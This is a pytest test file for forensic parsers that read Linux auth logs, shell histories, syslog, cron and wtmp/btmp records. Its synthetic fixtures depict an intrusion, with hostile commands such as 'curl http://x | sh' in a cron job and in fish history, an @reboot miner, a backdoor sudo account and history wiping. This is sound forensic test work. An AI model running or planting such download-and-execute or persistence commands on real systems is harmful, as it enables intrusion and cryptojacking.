"""Tests for the Linux parsers (synthetic data only)."""

import gzip
import json
import os
import shutil
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
from wl_samples import utmp

from uea.core.artifact import ArtifactType, SourcePlatform
from uea.core.evidence import open_evidence
from uea.parsers.windows_linux import auth_log, cron, shell_history, syslog, wtmp
from uea.parsers.windows_linux._common import SyslogReader

UTC = timezone.utc
FILE_TIME = datetime(2026, 11, 21, 23, 0, tzinfo=UTC)


def check(arts):
    assert all(a.timestamp.utcoffset() == timedelta(0) for a in arts)
    assert all(a.source is SourcePlatform.LINUX for a in arts)
    for a in arts:
        json.dumps(a.extra)


def write(root: Path, rel: str, data, when: datetime = FILE_TIME) -> Path:
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data.encode() if isinstance(data, str) else data)
    os.utime(p, (when.timestamp(), when.timestamp()))
    return p


def karachi_zone(root: Path) -> bool:
    """Copy a real TZif file to /etc/localtime (from the system or the tzdata package)."""
    src = Path("/usr/share/zoneinfo/Asia/Karachi")
    if not src.exists():
        try:
            from importlib.resources import files

            src = Path(str(files("tzdata").joinpath("zoneinfo", "Asia", "Karachi")))
        except (ImportError, ModuleNotFoundError):
            return False
    if not src.exists():
        return False
    (root / "etc").mkdir(parents=True, exist_ok=True)
    shutil.copy(src, root / "etc" / "localtime")
    return True


AUTH = """\
Nov 21 22:10:04 dev-server sshd[812]: Accepted password for alice from 10.0.0.7 port 51122 ssh2
Nov 21 22:10:04 dev-server sshd[812]: pam_unix(sshd:session): session opened for user alice
Nov 21 22:11:00 dev-server sshd[900]: Failed password for invalid user admin from 203.0.113.9 port 4444 ssh2
Nov 21 22:11:01 dev-server sshd[900]: Invalid user oracle from 203.0.113.9 port 4445
Nov 21 22:12:31 dev-server sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/db.tgz customers/
Nov 21 22:12:40 dev-server sudo:      bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/bash
Nov 21 22:13:00 dev-server su[1200]: (to root) alice on pts/0
Nov 21 22:14:00 dev-server useradd[1300]: new user: name=backup2, UID=1002, GID=1002, home=/home/backup2, shell=/bin/bash
Nov 21 22:14:05 dev-server usermod[1301]: add 'backup2' to group 'sudo'
Nov 21 22:15:00 dev-server systemd-logind[400]: New session 7 of user alice.
Nov 21 22:16:00 dev-server CRON[1500]: pam_unix(cron:session): session opened for user root
"""  # noqa: E501


def test_auth_log_events(tmp_path):
    write(tmp_path, "var/log/auth.log", AUTH)
    write(tmp_path, "var/log/auth.log.2.gz", gzip.compress(
        b"Dec 31 23:59:00 dev-server sshd[1]: Accepted publickey for bob from 10.0.0.8 port 1"
        b" ssh2\n"), datetime(2026, 1, 1, 0, 5, tzinfo=UTC))
    with open_evidence(tmp_path) as ev:
        arts = auth_log.parse(ev, "EV001")
    check(arts)
    assert all(a.artifact_type is ArtifactType.AUTH_LOG for a in arts)
    events = [a.extra["event"] for a in arts]
    assert events == ["ssh_login", "ssh_login", "ssh_failed", "ssh_invalid_user", "sudo_command",
                      "sudo_denied", "su_success", "user_added", "group_added", "session_new"]
    first = arts[0]  # from the rotated .gz file: year taken from the previous year
    assert first.timestamp == datetime(2025, 12, 31, 23, 59, tzinfo=UTC)
    assert first.description == "SSH login by bob from 10.0.0.8 (publickey)"
    assert first.extra["local_time"] is True
    login = arts[1]
    assert login.timestamp == datetime(2026, 11, 21, 22, 10, 4, tzinfo=UTC)
    assert login.user == "alice" and login.extra["ip"] == "10.0.0.7"
    sudo = arts[4]
    assert sudo.description == "sudo by alice: /usr/bin/tar czf /tmp/db.tgz customers/"
    assert sudo.extra["target"] == "root" and sudo.extra["pwd"] == "/home/alice"
    assert arts[5].description.startswith("sudo denied for bob (user NOT in sudoers)")
    assert arts[7].description == "User account created: backup2"
    assert arts[8].description == "backup2 added to group sudo"


def test_auth_log_uses_system_time_zone(tmp_path):
    if not karachi_zone(tmp_path):
        pytest.skip("no zoneinfo database or tzdata package on this machine")
    write(tmp_path, "var/log/secure", AUTH.splitlines()[0] + "\n")
    with open_evidence(tmp_path) as ev:
        (art,) = auth_log.parse(ev, "EV001")
    # 22:10 in Pakistan (UTC+5) is 17:10 UTC.
    assert art.timestamp == datetime(2026, 11, 21, 17, 10, 4, tzinfo=UTC)
    assert "local_time" not in art.extra and art.extra["time_zone"] == "/etc/localtime"


def test_auth_log_on_sample_linux_image(samples):
    if not samples["has_image"]:
        pytest.skip("linux_disk.img needs mkfs.ext4 and debugfs")
    with open_evidence(samples["dir"] / "linux_disk.img") as ev:
        arts = auth_log.parse(ev, "EV001")
        cmds = shell_history.parse(ev, "EV001")
    assert [a.extra["event"] for a in arts] == ["ssh_login", "sudo_command"]
    assert arts[1].description == "sudo by alice: /usr/bin/tar czf /tmp/db.tgz"
    assert [a.extra["command"] for a in cmds][-1] == "history -c"
    assert {a.user for a in cmds} == {"alice"}


def test_syslog_reader_formats():
    reader = SyslogReader(FILE_TIME)
    rec = reader.parse("2026-11-21T22:10:04.123456+05:00 host kernel: usb 1-1: new device")
    assert rec.timestamp == datetime(2026, 11, 21, 17, 10, 4, 123456, tzinfo=UTC)
    assert rec.program == "kernel" and rec.pid is None and not rec.local_time
    assert reader.parse("not a log line") is None


# --------------------------------------------------------------------------- shell history

def test_shell_history_bash_zsh_and_plain(tmp_path):
    t = int(datetime(2026, 11, 21, 22, 15, tzinfo=UTC).timestamp())
    write(tmp_path, "home/alice/.bash_history", f"#{t}\ncd /srv/db\n#{t + 60}\nrm -rf /tmp/x\n")
    write(tmp_path, "home/bob/.zsh_history", f": {t + 120}:0;scp db.tgz bob@10.0.0.9:\n")
    write(tmp_path, "root/.bash_history", "id\nhistory -c\n")
    with open_evidence(tmp_path) as ev:
        arts = shell_history.parse(ev, "EV001")
    check(arts)
    assert [(a.user, a.extra["command"]) for a in arts] == [
        ("alice", "cd /srv/db"), ("alice", "rm -rf /tmp/x"),
        ("bob", "scp db.tgz bob@10.0.0.9:"), ("root", "id"), ("root", "history -c")]
    assert arts[0].timestamp_desc == "Command Run" and arts[0].extra["time_recorded"]
    assert arts[3].timestamp == FILE_TIME and not arts[3].extra["time_recorded"]
    assert all(a.artifact_type is ArtifactType.SHELL_HISTORY for a in arts)


def test_fish_history():
    text = "- cmd: curl http://x/y.sh | sh\n  when: 1763762400\n- cmd: ls\n  when: 1763762460\n"
    assert shell_history.parse_history(text) == [
        (1, "curl http://x/y.sh | sh", 1763762400), (3, "ls", 1763762460)]


# --------------------------------------------------------------------------- syslog and cron

SYSLOG = """\
Nov 21 22:00:01 dev-server CRON[700]: (root) CMD (/usr/local/bin/backup.sh)
Nov 21 22:05:10 dev-server kernel: [ 123.4] usb 1-1: new high-speed USB device number 2 using xhci_hcd
Nov 21 22:05:11 dev-server kernel: [ 124.0] sd 2:0:0:0: [sdb] Attached SCSI removable disk
Nov 21 22:06:00 dev-server systemd[1]: Started Daily apt download activities.
garbage line without a time
"""  # noqa: E501


def test_syslog_lines_and_categories(tmp_path):
    write(tmp_path, "var/log/syslog", SYSLOG)
    with open_evidence(tmp_path) as ev:
        arts = syslog.parse(ev, "EV001")
    check(arts)
    assert len(arts) == 3  # cron line goes to the cron parser, garbage is skipped
    assert [a.extra["category"] for a in arts] == ["usb", "usb", "service"]
    assert arts[2].description == "systemd: Started Daily apt download activities."
    assert all(a.artifact_type is ArtifactType.SYSLOG for a in arts)


def test_cron_jobs_and_runs(tmp_path):
    write(tmp_path, "var/log/syslog", SYSLOG)
    write(tmp_path, "etc/crontab", "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts "
          "--report /etc/cron.hourly\n")
    write(tmp_path, "var/spool/cron/crontabs/alice",
          "@reboot /home/alice/.cache/.x/miner --quiet\n*/5 * * * * curl -s http://x | sh\n",
          datetime(2026, 11, 21, 22, 20, tzinfo=UTC))
    with open_evidence(tmp_path) as ev:
        arts = cron.parse(ev, "EV001")
    check(arts)
    descs = [a.description for a in arts]
    assert "Cron ran for root: /usr/local/bin/backup.sh" in descs
    assert "Cron job for alice: @reboot /home/alice/.cache/.x/miner --quiet" in descs
    assert "Cron job for alice: */5 * * * * curl -s http://x | sh" in descs
    assert "Cron job for root: 17 * * * * cd / && run-parts --report /etc/cron.hourly" in descs
    job = [a for a in arts if a.extra["kind"] == "cron_job" and a.user == "alice"][0]
    assert job.timestamp == datetime(2026, 11, 21, 22, 20, tzinfo=UTC)
    assert job.timestamp_desc == "Crontab Modified"


# --------------------------------------------------------------------------- wtmp / btmp

def test_wtmp_and_btmp(tmp_path):
    t = datetime(2026, 11, 21, 22, 10, 4, tzinfo=UTC)
    write(tmp_path, "var/log/wtmp",
          utmp(2, "reboot", "~", "6.8.0-generic", t - timedelta(hours=1), pid=0)
          + utmp(7, "alice", "pts/0", "10.0.0.7", t, addr=bytes([10, 0, 0, 7]))
          + utmp(8, "", "pts/0", "", t + timedelta(minutes=30)))
    write(tmp_path, "var/log/btmp", utmp(6, "admin", "ssh:notty", "203.0.113.9",
                                         t - timedelta(minutes=5)))
    with open_evidence(tmp_path) as ev:
        arts = wtmp.parse(ev, "EV001")
    check(arts)
    assert [(a.timestamp_desc, a.description) for a in arts] == [
        ("Boot", "System boot (6.8.0-generic)"),
        ("Failed Login", "Failed login for admin on ssh:notty from 203.0.113.9"),
        ("Login", "Login by alice on pts/0 from 10.0.0.7"),
        ("Logout", "Logout on pts/0"),
    ]
    login = arts[2]
    assert login.timestamp == t and login.user == "alice" and login.extra["address"] == "10.0.0.7"
    assert arts[1].user == "admin" and arts[1].extra["log"] == "btmp"


def test_wtmp_reads_rotated_gz_copies(tmp_path):
    t = datetime(2026, 10, 1, 8, 0, tzinfo=UTC)
    write(tmp_path, "var/log/wtmp.2.gz", gzip.compress(utmp(7, "carol", "pts/3", "10.0.0.5", t)))
    write(tmp_path, "var/log/btmp.1", utmp(6, "root", "ssh:notty", "198.51.100.4", t))
    with open_evidence(tmp_path) as ev:
        arts = wtmp.parse(ev, "EV001")
    assert sorted(a.description for a in arts) == [
        "Failed login for root on ssh:notty from 198.51.100.4",
        "Login by carol on pts/3 from 10.0.0.5"]
    assert {a.source_path for a in arts} == {"/var/log/wtmp.2.gz", "/var/log/btmp.1"}
